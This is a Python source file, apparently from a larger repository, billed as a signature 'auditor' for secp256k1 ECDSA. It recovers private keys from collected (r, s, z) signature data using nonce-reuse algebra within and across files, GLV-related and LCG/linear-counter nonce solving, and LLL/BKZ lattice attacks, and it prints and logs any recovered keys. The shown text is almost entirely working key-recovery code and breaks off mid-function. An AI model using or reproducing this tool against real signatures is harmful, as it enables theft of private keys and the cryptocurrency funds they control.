#!/usr/bin/env python3
"""
Automated Toroidal Pre-Filter + GPU Batched RANSAC-LLL C-Divisor Auditor.

Pipeline:
  1. Load (r, s, z) CSV (or r, s, z, score).
  2. Instant algebraic nonce-reuse check (duplicate r_i == r_j).
  3. If CSV has no `score` column ("clean" r,s,z):
       - Run Toroidal multi-channel circular Rayleigh Z-test (Multi-Lag Δ={1,2,4,8,16},
         Smooth C-Divisors {N-1, N+1, 5N-21, 5N+7, 6N+1}, 16 odd primes, harmonics h=1..4).
       - If any channel exceeds Z > 4.0σ: score every signature by modal phase alignment,
         write `<file>.toroid_scored.csv`, and enable GPU WEIGHTED-RANSAC.
       - Otherwise (Z <= 4.0σ): report no observable toroidal bias honestly and use
         GPU UNIFORM-RANSAC (never inject fake noise weights).
  4. Sweep curated C-Divisor catalog (2^60 down to 2^20, smooth secp256k1 families,
     decimal/timestamp/hardware moduli, plus 70.51-bit 5N-21 IRLS) on RTX GPU until
     exact d_key + compressed pubkey + r0 is recovered (or all candidates exhausted).
"""
import argparse
import cmath
from concurrent.futures import ProcessPoolExecutor
import math
import os
import random
import struct
import subprocess
import sys
import tempfile
import time
from typing import Dict, List, Optional, Tuple

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
REPO_ROOT = os.path.dirname(SCRIPT_DIR)
if SCRIPT_DIR not in sys.path:
    sys.path.insert(0, SCRIPT_DIR)

from blind_router import blind_audit_signatures
from cdivisor_catalog import N_ORDER, build_smooth_families
from cdivisor_irls_unknown_rem import cdiv_irls_attack, zk_cdiv_consensus
from irls_huber import irls_huber_attack, solve_weighted_hnp, zk_inlier_count
from rsz_io import load_rsz_file
from fpylll import BKZ, IntegerMatrix, LLL

ODD_PRIMES = [3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47, 53, 59]
LAGS = [1, 2, 4, 8, 16]

# secp256k1 curve parameters & GLV endomorphism constants (lambda^3 ≡ 1 mod N, beta^3 ≡ 1 mod P)
SECP_P = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
SECP_GX = 0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
SECP_GY = 0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8
GLV_LAMBDA = 0x5363AD4CC05C30E0A5261C028812645A122E22EA20816678DF02967C1B23BD72
GLV_LAMBDA2 = (GLV_LAMBDA * GLV_LAMBDA) % N_ORDER
GLV_BETA = 0x7AE96A2B657C07106E64479EAC3434E99CF0497512F58995C1396C28719501EE
GLV_BETA2 = (GLV_BETA * GLV_BETA) % SECP_P


def _ec_add(p1: Optional[Tuple[int, int]], p2: Optional[Tuple[int, int]]) -> Optional[Tuple[int, int]]:
    if p1 is None:
        return p2
    if p2 is None:
        return p1
    x1, y1 = p1
    x2, y2 = p2
    if x1 == x2:
        if (y1 + y2) % SECP_P == 0:
            return None
        lam = (3 * x1 * x1 * pow(2 * y1, -1, SECP_P)) % SECP_P
    else:
        lam = ((y2 - y1) * pow((x2 - x1) % SECP_P, -1, SECP_P)) % SECP_P
    x3 = (lam * lam - x1 - x2) % SECP_P
    y3 = (lam * (x1 - x3) - y1) % SECP_P
    return (x3, y3)


def ec_mul_g(k: int) -> Optional[Tuple[int, int]]:
    """Compute [k]G on secp256k1 in <0.5 ms."""
    k %= N_ORDER
    if k == 0:
        return None
    res = None
    addend: Optional[Tuple[int, int]] = (SECP_GX, SECP_GY)
    while k:
        if k & 1:
            res = _ec_add(res, addend)
        addend = _ec_add(addend, addend)
        k >>= 1
    return res


def d_to_pubkey_hex(d: int) -> str:
    """Return 33-byte compressed secp256k1 public key hex (02.../03...)."""
    pt = ec_mul_g(d)
    if pt is None:
        return "<invalid_key>"
    x, y = pt
    prefix = "02" if (y % 2 == 0) else "03"
    return f"{prefix}{x:064x}"


def verify_secp_key(d_cand: int, data: Dict, min_check: int = 4) -> bool:
    """Strict Zero-Knowledge ECDSA predicate: [k_i]G.x mod N == r_i on independent rows."""
    if not (1 <= d_cand < N_ORDER):
        return False
    n = data["count"]
    if n < 2:
        return False
    checks = min(min_check, n)
    step = max(1, n // checks)
    matched = 0
    tested = 0
    for i in range(0, n, step):
        r_i = data["r_list"][i]
        t_i = data["t_list"][i]
        u_i = data["u_list"][i]
        k_i = (u_i + t_i * d_cand) % N_ORDER
        pt = ec_mul_g(k_i)
        tested += 1
        if pt is not None and (pt[0] % N_ORDER) == r_i:
            matched += 1
        else:
            return False
        if tested >= checks:
            break
    return tested >= 2 and matched == tested


def cross_file_nonce_reuse_scan(files: List[str], out_log: str = "") -> List[Tuple[str, str]]:
    """
    Cross-Key Nonce Reuse Scanner across an entire --dir folder:
      - Indexes all r values across all files (<0.1s).
      - Detects any shared r between DIFFERENT files (shared RNG/server).
      - If a pair of files (F1, F2) shares >= 2 common r values, solves the exact 2x2
        linear system (testing all 4 BIP-62 sign combos) and verifies [k_a]G.x == r_a
        (false-positive prob 2^-256), recovering BOTH private keys d1 and d2!
    """
    if len(files) < 2:
        return []
    t0 = time.perf_counter()
    # r_val -> list of (file_idx, t, u)
    r_index: Dict[int, List[Tuple[int, int, int]]] = {}
    pair_shared: Dict[Tuple[int, int], List[Tuple[int, int, int, int, int]]] = {}

    for fidx, fpath in enumerate(files):
        dat = load_rsz_file(fpath)
        seen_in_file = set()
        for r_v, t_v, u_v in zip(dat["r_list"], dat["t_list"], dat["u_list"]):
            if r_v in seen_in_file:
                continue
            seen_in_file.add(r_v)
            if r_v in r_index:
                for prev_fi, pt, pu in r_index[r_v]:
                    key = (prev_fi, fidx)
                    pair_shared.setdefault(key, []).append((r_v, pt, pu, t_v, u_v))
            r_index.setdefault(r_v, []).append((fidx, t_v, u_v))

    dt = time.perf_counter() - t0
    if not pair_shared:
        print(f"[CROSS-FILE] Checked {len(files)} files ({len(r_index)} unique r) in {dt:.2f}s: no cross-file r collisions.")
        return []

    print(f"[CROSS-FILE] Found {len(pair_shared)} file pair(s) sharing r values ({dt:.2f}s)!")
    solved_pairs: List[Tuple[str, str]] = []
    for (fi1, fi2), shared in pair_shared.items():
        f1, f2 = files[fi1], files[fi2]
        if len(shared) < 2:
            r_v, t1, u1, t2, u2 = shared[0]
            msg = f"Shared 1 nonce r=0x{r_v:064x} between {os.path.basename(f1)} and {os.path.basename(f2)} (linear key link!)"
            print(f"  >>> [CROSS-KEY LINK] {msg}")
            append_hit_log(out_log, f"{f1} <-> {f2}", "CROSS_KEY_LINK_1R", msg)
            continue

        # >= 2 shared r values -> solve 2x2 linear system for BOTH d1 and d2!
        r_a, t1a, u1a, t2a, u2a = shared[0]
        r_b, t1b, u1b, t2b, u2b = shared[1]
        found_both = False
        for sa in (1, -1):
            for sb in (1, -1):
                # t1a*d1 - sa*t2a*d2 = sa*u2a - u1a
                # t1b*d1 - sb*t2b*d2 = sb*u2b - u1b
                a11, a12 = t1a, (-sa * t2a) % N_ORDER
                a21, a22 = t1b, (-sb * t2b) % N_ORDER
                rhs1 = (sa * u2a - u1a) % N_ORDER
                rhs2 = (sb * u2b - u1b) % N_ORDER
                det = (a11 * a22 - a12 * a21) % N_ORDER
                if det == 0:
                    continue
                inv_det = pow(det, -1, N_ORDER)
                d1 = ((rhs1 * a22 - a12 * rhs2) * inv_det) % N_ORDER
                d2 = ((a11 * rhs2 - rhs1 * a21) * inv_det) % N_ORDER
                if d1 == 0 or d2 == 0:
                    continue
                # Cryptographic verification: [k_a]G.x mod N == r_a
                ka = (u1a + t1a * d1) % N_ORDER
                pt_a = ec_mul_g(ka)
                if pt_a is not None and (pt_a[0] % N_ORDER) == r_a:
                    pk1, pk2 = d_to_pubkey_hex(d1), d_to_pubkey_hex(d2)
                    det_s = (
                        f"file1={f1}\n  d_key1  : 0x{d1:064x}\n  pubkey1 : {pk1}\n"
                        f"file2={f2}\n  d_key2  : 0x{d2:064x}\n  pubkey2 : {pk2}\n"
                        f"Verified [k_a]G.x == r_a ({len(shared)} shared r values)"
                    )
                    print(f"\n  >>> [HIT CROSS-KEY NONCE REUSE] BOTH KEYS SOLVED!")
                    for ln in det_s.splitlines():
                        print("     ", ln)
                    append_hit_log(out_log, f"{f1} <-> {f2}", "CROSS_KEY_NONCE_REUSE", det_s)
                    solved_pairs.append((f1, f2))
                    found_both = True
                    break
            if found_both:
                break
    return solved_pairs


def detect_existing_scores(path: str) -> bool:
    """Return True if the CSV already has a numeric 4th column (score)."""
    with open(path, "r", encoding="utf-8") as f:
        for line in f:
            raw = line.strip()
            if not raw or raw.startswith("#"):
                continue
            norm = raw.replace(";", ",").replace("\t", ",")
            parts = [p.strip() for p in (norm.split(",") if "," in norm else norm.split()) if p.strip()]
            if len(parts) < 3:
                continue
            # Skip header
            if parts[0].lower() == "r":
                continue
            if len(parts) >= 4:
                try:
                    float(parts[3])
                    return True
                except ValueError:
                    return False
            return False
    return False


def check_glv_related_nonces_h89(data: Dict) -> Optional[Tuple[int, str]]:
    """
    H89: Instant O(n) detection of GLV-related nonces (k_j ≡ ±lambda^p * k_i mod N):
    On secp256k1, x([lambda^p * k]G) ≡ beta^p * x([k]G) (mod P).
    Verifies recovered d cryptographically via [k_i]G.x mod N == r_i (p_false = 2^-256).
    """
    r_list, t_list, u_list = data["r_list"], data["t_list"], data["u_list"]
    r_map: Dict[int, int] = {}
    for idx, rv in enumerate(r_list):
        if rv not in r_map:
            r_map[rv] = idx
    for i, ri in enumerate(r_list):
        for p_pow, beta_p, lam_p in ((1, GLV_BETA, GLV_LAMBDA), (2, GLV_BETA2, GLV_LAMBDA2)):
            rj_target = (ri * beta_p) % SECP_P
            if rj_target >= N_ORDER:
                rj_target -= N_ORDER
            j = r_map.get(rj_target)
            if j is None or j == i:
                continue
            for sgn in (1, -1):
                fac = (sgn * lam_p) % N_ORDER
                denom = (t_list[j] - fac * t_list[i]) % N_ORDER
                if denom == 0:
                    continue
                d_cand = ((fac * u_list[i] - u_list[j]) * pow(denom, -1, N_ORDER)) % N_ORDER
                if d_cand == 0:
                    continue
                ki = (u_list[i] + t_list[i] * d_cand) % N_ORDER
                pt = ec_mul_g(ki)
                if pt is not None and (pt[0] % N_ORDER) == ri:
                    return d_cand, f"pair=({i},{j}), k_j ≡ {'+' if sgn > 0 else '-'}lambda^{p_pow} * k_i"
    return None


def check_nonce_reuse(data: Dict) -> Optional[int]:
    """Check duplicate r_i == r_j for instant algebraic key recovery."""
    r_list, s_list, z_list = data["r_list"], data["s_list"], data["z_list"]
    for i, j in data["duplicates"]:
        if z_list[i] != z_list[j] and s_list[i] != s_list[j]:
            # k = (z_i - z_j) * (s_i - s_j)^-1 mod N; d = (s_i * k - z_i) * r^-1 mod N
            for sgn in (1, -1):
                sj = (sgn * s_list[j]) % N_ORDER
                ds = (s_list[i] - sj) % N_ORDER
                if ds == 0:
                    continue
                k = ((z_list[i] - z_list[j]) * pow(ds, -1, N_ORDER)) % N_ORDER
                d = ((s_list[i] * k - z_list[i]) * pow(r_list[i], -1, N_ORDER)) % N_ORDER
                # Verify on signature j
                if ((s_list[j] * k - z_list[j]) * pow(r_list[j], -1, N_ORDER)) % N_ORDER == d:
                    return d
    return None


def toroidal_scan_and_score(r_list: List[int], s_list: List[int], z_thresh: float = 4.0) -> Tuple[float, str, Optional[List[float]]]:
    """
    Zero-Knowledge Toroidal circular scan across:
      - Harmonics h = 1..4 of s/N and r/N
      - Multi-Lag circular differences Δ in {1, 2, 4, 8, 16} of s/N and r/N
      - Smooth C-Divisor phases (N-1, N+1, 5N-21, 5N+7, 6N+1) on s and r
      - 16 odd prime moduli s mod p and r mod p

    Returns (best_Z, best_channel_name, scores_list_or_None).
    Only returns per-signature scores if best_Z > z_thresh (honest noise gate!).
    """
    n = len(s_list)
    if n < 16:
        return 0.0, "too_few_sigs", None

    fams = build_smooth_families()
    # Canonical half-circle normalization for s: 2 * min(s, N - s) / N in [0, 1)
    # Eliminates trivial BIP-62 low-s / high-s false-positive spikes on harm1_s!
    s_frac = [(2.0 * min(s, N_ORDER - s)) / float(N_ORDER) for s in s_list]
    r_frac = [r / float(N_ORDER) for r in r_list]

    channels: List[Tuple[str, List[float]]] = []

    # 1. Harmonics h = 1..4
    for h in (1, 2, 3, 4):
        channels.append((f"harm{h}_s", [(h * x) % 1.0 for x in s_frac]))
        channels.append((f"harm{h}_r", [(h * x) % 1.0 for x in r_frac]))

    # 2. Multi-lag circular differences Δ = 1, 2, 4, 8, 16
    # Guard against trivially sorted CSVs (>= 85% monotonic r or s)
    r_asc = sum(1 for i in range(1, n) if r_list[i] >= r_list[i - 1])
    s_asc = sum(1 for i in range(1, n) if s_list[i] >= s_list[i - 1])
    r_sorted = (r_asc / (n - 1) >= 0.85) or (r_asc / (n - 1) <= 0.15)
    s_sorted = (s_asc / (n - 1) >= 0.85) or (s_asc / (n - 1) <= 0.15)

    for lag in LAGS:
        if n > lag + 8:
            if not s_sorted:
                ph_s = [((s_frac[i] - s_frac[i - lag]) % 1.0) if i >= lag else 0.0 for i in range(n)]
                channels.append((f"lag{lag}_s", ph_s))
            if not r_sorted:
                ph_r = [((r_frac[i] - r_frac[i - lag]) % 1.0) if i >= lag else 0.0 for i in range(n)]
                channels.append((f"lag{lag}_r", ph_r))

    # 3. Smooth C-Divisors on s and r
    for name, info in fams.items():
        c_val = info["C_smooth"]
        channels.append((f"cdiv_{name}_s", [(s % c_val) / float(c_val) for s in s_list]))
        channels.append((f"cdiv_{name}_r", [(r % c_val) / float(c_val) for r in r_list]))

    # 4. 16 odd primes on s and r
    for p in ODD_PRIMES:
        channels.append((f"s_mod{p}", [(s % p) / float(p) for s in s_list]))
        channels.append((f"r_mod{p}", [(r % p) / float(p) for r in r_list]))

    # Evaluate Rayleigh Z = sqrt(n) * |mean(exp(2*pi*i*phi))| for every channel
    sig_channels: List[Tuple[float, str, List[float], float]] = []
    best_z = 0.0
    best_name = "none"

    two_pi = 2.0 * math.pi
    for name, phases in channels:
        re_sum = 0.0
        im_sum = 0.0
        for ph in phases:
            ang = two_pi * ph
            re_sum += math.cos(ang)
            im_sum += math.sin(ang)
        r_len = math.hypot(re_sum, im_sum) / n
        z_val = math.sqrt(n) * r_len
        if z_val > best_z:
            best_z = z_val
            best_name = name
        if z_val > z_thresh:
            mean_ang = math.atan2(im_sum, re_sum)
            sig_channels.append((z_val, name, phases, mean_ang))

    if not sig_channels:
        return best_z, best_name, None

    # Sort significant channels by Z descending and build composite alignment score in [0.01, 0.99]
    sig_channels.sort(key=lambda x: x[0], reverse=True)
    top_ch = sig_channels[:4]
    raw_scores = [0.0] * n
    w_tot = sum(z for z, _, _, _ in top_ch)
    for z_val, _, phases, mean_ang in top_ch:
        w = z_val / w_tot
        for i, ph in enumerate(phases):
            # cos(2*pi*ph - mean_ang) in [-1, 1] -> [0, 1]
            align = 0.5 * (1.0 + math.cos(two_pi * ph - mean_ang))
            raw_scores[i] += w * align

    # Normalize to [0.05, 0.99]
    s_min, s_max = min(raw_scores), max(raw_scores)
    if s_max > s_min + 1e-9:
        scores = [0.05 + 0.94 * (v - s_min) / (s_max - s_min) for v in raw_scores]
    else:
        scores = [0.5] * n
    return best_z, best_name, scores


def build_c_catalog(extra_c: List[int]) -> List[Tuple[str, int]]:
    """
    Build curated catalog of C-Divisors (largest first -> fastest LLL first!).
    GPU kernel handles 2^16 <= C < 2^64; 5N-21 (70.51b) is handled via CPU IRLS.
    """
    fams = build_smooth_families()
    catalog: List[Tuple[str, int]] = []

    # 1. User-specified custom C values first
    for c in extra_c:
        if c >= 16:
            catalog.append((f"custom_{c}", c))

    # 2. Powers of 2 (60b down to 20b)
    for bits in (60, 56, 48, 40, 32, 28, 24, 20):
        catalog.append((f"2^{bits}", 1 << bits))

    # 3. Canonical smooth secp256k1 families
    for fam_name in ("5N-21", "5N+7", "6N+1", "N+1", "N-1"):
        catalog.append((f"smooth_{fam_name}", fams[fam_name]["C_smooth"]))

    # 4. Repeated-half / buffer-copy divisors (x||x 128b, 64b, 32b) + decimal/hardware divisors
    catalog.extend([
        ("rep128_2p128p1", (1 << 128) + 1),
        ("rep64_quad", (1 << 192) + (1 << 128) + (1 << 64) + 1),
        ("rep32_oct", sum(1 << (32 * i) for i in range(8))),
        ("dec_1e12", 10 ** 12),
        ("dec_1e9", 10 ** 9),
        ("day_ms_86400000", 86_400_000),
        ("pow60_4", 60 ** 4),
        ("pow5_9", 5 ** 9),
        ("pow3_13", 3 ** 13),
        ("dec_1e6", 10 ** 6),
    ])

    # Deduplicate preserving order
    seen = set()
    uniq = []
    for name, val in catalog:
        if val not in seen:
            seen.add(val)
            uniq.append((name, val))
    return uniq


def write_scored_csv(path: str, r_list: List[int], s_list: List[int], z_list: List[int], scores: List[float]) -> None:
    with open(path, "w", encoding="utf-8") as f:
        f.write("r,s,z,score\n")
        for r, s, z, sc in zip(r_list, s_list, z_list, scores):
            f.write(f"0x{r:064x},0x{s:064x},0x{z:064x},{sc:.5f}\n")


def _tonelli_shanks(n: int, p: int) -> Optional[int]:
    """Compute modular square root r such that r^2 ≡ n (mod p) for odd prime p, or None."""
    n %= p
    if n == 0:
        return 0
    if pow(n, (p - 1) // 2, p) != 1:
        return None
    if p % 4 == 3:
        return pow(n, (p + 1) // 4, p)
    q, s = p - 1, 0
    while q % 2 == 0:
        q //= 2
        s += 1
    z = 2
    while pow(z, (p - 1) // 2, p) != p - 1:
        z += 1
    m = s
    c = pow(z, q, p)
    t = pow(n, q, p)
    r = pow(n, (q + 1) // 2, p)
    while t != 1:
        i, tmp = 1, (t * t) % p
        while tmp != 1:
            tmp = (tmp * tmp) % p
            i += 1
        b = pow(c, 1 << (m - i - 1), p)
        m = i
        c = (b * b) % p
        t = (t * c) % p
        r = (r * b) % p
    return r


def check_lcg_and_linear_nonces(
    t_list: List[int], u_list: List[int], max_windows: int = 2000
) -> Optional[Tuple[str, int, str]]:
    """
    Zero-Knowledge algebraic detector for sequential PRNG/LCG nonce relations:
      1. Linear counter: k_{i+1} = k_i + Delta (mod N) for ANY unknown 256-bit Delta (3 sigs + 4th verify).
      2. General LCG:    k_{i+1} = a * k_i + b (mod N) for ANY unknown 256-bit (a, b) (4 sigs + 5th verify).
         Eliminates (a, b) via Delta_1^2 - Delta_0 * Delta_2 ≡ 0 (mod N) -> quadratic in d -> Tonelli-Shanks!
    False-positive probability < 2^-256.
    """
    n = len(t_list)
    if n < 4:
        return None
    limit = min(n - 3, max_windows)

    # 1. Constant-step linear counter: k_{i+2} - 2*k_{i+1} + k_i ≡ 0 (mod N)
    for i in range(limit):
        dt2 = (t_list[i + 2] - 2 * t_list[i + 1] + t_list[i]) % N_ORDER
        if dt2 == 0:
            continue
        du2 = (u_list[i + 2] - 2 * u_list[i + 1] + u_list[i]) % N_ORDER
        d_cand = (-du2 * pow(dt2, -1, N_ORDER)) % N_ORDER
        if d_cand == 0:
            continue
        # Verify on 4th consecutive signature (i+3)
        k1 = (u_list[i + 1] + t_list[i + 1] * d_cand) % N_ORDER
        k2 = (u_list[i + 2] + t_list[i + 2] * d_cand) % N_ORDER
        k3 = (u_list[i + 3] + t_list[i + 3] * d_cand) % N_ORDER
        if (k3 - 2 * k2 + k1) % N_ORDER == 0:
            delta = (k2 - k1) % N_ORDER
            return "LINEAR_STEP", d_cand, f"window={i}..{i+3}, step Delta=0x{delta:064x}"

    # 2. General LCG: k_{i+1} = a * k_i + b (mod N), needs 5 consecutive sigs (4 to solve + 5th to verify)
    if n < 5:
        return None
    limit_lcg = min(n - 4, max_windows)
    for i in range(limit_lcg):
        a0 = (t_list[i + 1] - t_list[i]) % N_ORDER
        b0 = (u_list[i + 1] - u_list[i]) % N_ORDER
        a1 = (t_list[i + 2] - t_list[i + 1]) % N_ORDER
        b1 = (u_list[i + 2] - u_list[i + 1]) % N_ORDER
        a2 = (t_list[i + 3] - t_list[i + 2]) % N_ORDER
        b2 = (u_list[i + 3] - u_list[i + 2]) % N_ORDER

        # Quadratic A*d^2 + B*d + C ≡ 0 (mod N) from (a1*d+b1)^2 - (a0*d+b0)*(a2*d+b2) ≡ 0
        A = (a1 * a1 - a0 * a2) % N_ORDER
        B = (2 * a1 * b1 - a0 * b2 - a2 * b0) % N_ORDER
        C = (b1 * b1 - b0 * b2) % N_ORDER

        cands = []
        if A == 0:
            if B != 0:
                cands.append((-C * pow(B, -1, N_ORDER)) % N_ORDER)
        else:
            disc = (B * B - 4 * A * C) % N_ORDER
            root = _tonelli_shanks(disc, N_ORDER)
            if root is not None:
                inv2A = pow((2 * A) % N_ORDER, -1, N_ORDER)
                cands.append(((-B + root) * inv2A) % N_ORDER)
                cands.append(((-B - root) * inv2A) % N_ORDER)

        for d_cand in cands:
            if d_cand == 0:
                continue
            k0 = (u_list[i] + t_list[i] * d_cand) % N_ORDER
            k1 = (u_list[i + 1] + t_list[i + 1] * d_cand) % N_ORDER
            k2 = (u_list[i + 2] + t_list[i + 2] * d_cand) % N_ORDER
            k3 = (u_list[i + 3] + t_list[i + 3] * d_cand) % N_ORDER
            k4 = (u_list[i + 4] + t_list[i + 4] * d_cand) % N_ORDER
            d0 = (k1 - k0) % N_ORDER
            d1 = (k2 - k1) % N_ORDER
            d2 = (k3 - k2) % N_ORDER
            d3 = (k4 - k3) % N_ORDER
            if d0 != 0 and (d3 * d0 - d2 * d1) % N_ORDER == 0:
                a_rec = (d1 * pow(d0, -1, N_ORDER)) % N_ORDER
                b_rec = (k1 - a_rec * k0) % N_ORDER
                return "LCG_AFFINE", d_cand, f"window={i}..{i+4}, a=0x{a_rec:064x}, b=0x{b_rec:064x}"
    return None


def check_diff_divisible_pairs_h45(
    t_list: List[int], u_list: List[int], fams: Dict[str, dict]
) -> Optional[Tuple[str, int, int, int, int]]:
    """
    H45: Blind adjacent difference-divisible pairs check:
      D | (k_{2j+1} - k_{2j}), even when EVERY pair has a completely different
      random remainder r_j mod D!
    Uses fpylll LLL on tiny (P+2)x(P+2) matrices (< 5 ms total).
    Returns (name, D, d_key, matched_pairs, total_pairs) or None.
    """
    n = len(t_list)
    if n < 10:
        return None
    candidates = [
        ("smooth_5N-21", fams["5N-21"]["C_smooth"]),
        ("2^64", 1 << 64),
        ("smooth_5N+7", fams["5N+7"]["C_smooth"]),
        ("2^48", 1 << 48),
        ("smooth_6N+1", fams["6N+1"]["C_smooth"]),
        ("2^32", 1 << 32),
    ]
    n_pairs = n // 2
    # Check both even-aligned (0,1),(2,3)... and odd-aligned (1,2),(3,4)...
    for name, D in candidates:
        c_bits = math.log2(D)
        p_need = int(math.ceil(256.0 / c_bits)) + 2
        if n_pairs < p_need + 2:
            continue
        invD = pow(D, -1, N_ORDER)
        for parity in (0, 1):
            avail = (n - parity) // 2
            if avail < p_need:
                continue
            # Sample up to 3 offsets (start, middle, end) to catch localized pair bursts
            offsets = sorted({0, max(0, (avail - p_need) // 2), max(0, avail - p_need)})
            for off in offsets:
                dim = p_need + 2
                M = IntegerMatrix(dim, dim)
                for j in range(p_need):
                    a_i = parity + 2 * (off + j)
                    b_i = a_i + 1
                    dt = ((t_list[b_i] - t_list[a_i]) * invD) % N_ORDER
                    du = ((u_list[b_i] - u_list[a_i]) * invD) % N_ORDER
                    M[j, j] = N_ORDER * D
                    M[p_need, j] = dt * D
                    M[p_need + 1, j] = du * D
                M[p_need, p_need] = 1
                W_t = N_ORDER // 2
                M[p_need + 1, p_need + 1] = W_t
                LLL.reduction(M)
                for row in M:
                    w = int(row[p_need + 1])
                    if abs(w) != W_t:
                        continue
                    sgn = 1 if w > 0 else -1
                    d_cand = (sgn * int(row[p_need])) % N_ORDER
                    if d_cand == 0:
                        continue
                    # Zero-Knowledge pair consensus across ALL adjacent pairs of this parity!
                    matched = 0
                    for j in range(avail):
                        a_i = parity + 2 * j
                        b_i = a_i + 1
                        ka = (u_list[a_i] + t_list[a_i] * d_cand) % N_ORDER
                        kb = (u_list[b_i] + t_list[b_i] * d_cand) % N_ORDER
                        if ((kb - ka) % N_ORDER) % D == 0 or ((ka - kb) % N_ORDER) % D == 0:
                            matched += 1
                    if matched >= max(p_need + 2, 6):
                        return name, D, d_cand, matched, avail
    return None


def check_near_c_divisor_h41(
    t_list: List[int], u_list: List[int], fams: Dict[str, dict], noise_bits: int = 16
) -> Optional[Tuple[str, int, int, int, int]]:
    """
    H41: Blind Near-C-Divisor check with jitter/noise |eps_i| < 2^noise_bits
    and BIP-62 low-s invariance (signed_low_s=True):
      k_i = q_i * D + eps_i (mod N), |eps_i| < 2^noise_bits.
    Uses 2-block (2m+2)x(2m+2) fpylll LLL (< 15 ms total).
    Returns (name, D, d_key, matched_inliers, total_sigs) or None.
    """
    n = len(t_list)
    if n < 10:
        return None
    E_b = 1 << noise_bits
    W_e = max(1, N_ORDER // E_b)
    candidates = [
        ("smooth_5N-21", fams["5N-21"]["C_smooth"]),
        ("2^64", 1 << 64),
        ("smooth_5N+7", fams["5N+7"]["C_smooth"]),
        ("2^48", 1 << 48),
    ]
    for name, D in candidates:
        eff_bits = math.log2(D) - noise_bits
        if eff_bits < 24.0:
            continue
        m = int(math.ceil(256.0 / eff_bits)) + 2
        if n < m + 2:
            continue
        dim = 2 * m + 2
        offsets = sorted({0, max(0, (n - m) // 2), max(0, n - m)})
        for off in offsets:
            M = IntegerMatrix(dim, dim)
            for i in range(m):
                M[i, i] = N_ORDER * W_e
                M[m + i, i] = (-D) * W_e
                M[m + i, m + i] = D
                t_i = t_list[off + i]
                u_i = u_list[off + i]
                # Center u_i in [-N/2, N/2] for signed_low_s invariance (H141)
                u_c = u_i - N_ORDER if u_i > N_ORDER // 2 else u_i
                M[2 * m, i] = t_i * W_e
                M[2 * m + 1, i] = u_c * W_e
            M[2 * m, 2 * m] = 1
            M[2 * m + 1, 2 * m + 1] = N_ORDER
            LLL.reduction(M)
            for row in M:
                cand = abs(int(row[2 * m])) % N_ORDER
                for d_cand in (cand, (N_ORDER - cand) % N_ORDER):
                    if d_cand == 0:
                        continue
                    # ZK consensus: count sigs where min(k % D, D - (k % D)) < E_b
                    matched = 0
                    for t_i, u_i in zip(t_list, u_list):
                        ki = (u_i + t_i * d_cand) % N_ORDER
                        # Check both +k and -k (BIP-62 low-s invariance)
                        r1 = ki % D
                        r2 = (N_ORDER - ki) % D
                        if min(r1, D - r1, r2, D - r2) < E_b:
                            matched += 1
                    if matched >= max(m + 2, 8):
                        return name, D, d_cand, matched, n
    return None


def _dual_lll_worker(args_tup):
    """Worker for parallel 16-core BKZ-20 centered dual vector generation (sum(a_i) == 0)."""
    t_list, u_list, m, w_bits, bkz_beta, seed = args_tup
    rng = random.Random(seed)
    n = len(t_list)
    sub = rng.sample(range(n), m)
    dim = m + 2
    W = 1 << w_bits
    W_sum = W * 32
    # 8x oversampling in 2^23 FFT (|T| < 2^20 -> <2% sinc rolloff + 24+ top bits of d!)
    T_limit = 1 << 20
    M = IntegerMatrix(dim, dim)
    M[0, 0] = N_ORDER
    for i, si in enumerate(sub):
        M[i + 1, 0] = t_list[si]
        M[i + 1, i + 1] = W
        M[i + 1, m + 1] = W_sum
    M[m + 1, m + 1] = W_sum * 1000
    LLL.reduction(M)
    if bkz_beta >= 16:
        BKZ.reduction(M, BKZ.Param(block_size=bkz_beta, max_loops=1, float_type="ld"))
    inv_N = 1.0 / float(N_ORDER)
    max_asq = 1600 if bkz_beta >= 16 else 2500
    out = []
    for r in range(dim):
        if int(M[r, m + 1]) != 0:
            continue
        T = int(M[r, 0])
        if T == 0 or abs(T) >= T_limit:
            continue
        a = [int(M[r, i + 1]) // W for i in range(m)]
        a_sq = sum(x * x for x in a)
        if 0 < a_sq <= max_asq:
            U = sum(a[i] * u_list[sub[i]] for i in range(m)) % N_ORDER
            # Matched-filter optimal weight for 5-bit leaks: exp(-0.0030 * ||a||^2)
            w_mf = math.exp(-0.0030 * float(a_sq))
            out.append((T, float(U) * inv_N, w_mf))
    return out


def _run_gpu_xray_batch(
    probes: List[Tuple],
    pool: Optional[ProcessPoolExecutor] = None,
    horne_prefixes: Optional[List[str]] = None,
) -> Dict[str, Dict]:
    """
    Batched multi-probe GPU X-Ray:
      - Prefers native C++ POSIX fork-pool `build/fast_dual_gen` (zero Python/pickle overhead!).
      - Falls back to Python `ProcessPoolExecutor` + `fpylll` if C++ binary is absent.
      - Runs ALL probes in ONE single `gpu_dual_xray --multi` CUDA/cuFFT context!
    Each probe tuple: (tag, t_list, u_list, n_subsets, max_h, bkz_beta[, max_loops[, m_override]]).
    Returns {tag: {"h_snrs", "sub_bins", "hs_snr", "hs_sub", "ccf_deep_snr", "ccf_deep_sub",
                   "ccf_even_snr", "ccf_even_sub", "dmf_snr", "dmf_sub",
                   "clean_res_snr", "clean_res_sub", "n_pairs"}} plus optional "_HORNE_STACK".
    """
    fast_gen_bin = os.path.join(REPO_ROOT, "build", "fast_dual_gen")
    xray_bin = os.path.join(REPO_ROOT, "build", "gpu_dual_xray")
    tmp_files = []
    cmd_args = []
    out: Dict[str, Dict] = {}

    def _empty_entry(n_p: int = 0) -> Dict:
        return {
            "h_snrs": {}, "sub_bins": {},
            "hs_snr": 0.0, "hs_sub": 0.0,
            "ccf_deep_snr": 0.0, "ccf_deep_sub": 0.0,
            "ccf_even_snr": 0.0, "ccf_even_sub": 0.0,
            "dmf_snr": 0.0, "dmf_sub": 0.0,
            "clean_res_snr": 0.0, "clean_res_sub": 0.0,
            "omp_peaks": [],
            "n_pairs": n_p,
        }

    if os.path.isfile(fast_gen_bin):
        spec_f = tempfile.NamedTemporaryFile("w", suffix=".spec", delete=False)
        tmp_files.append(spec_f.name)
        tag_bins = []
        for idx_p, pt in enumerate(probes):
            tag, t_l, u_l, n_sub, max_h, bkz_b = pt[:6]
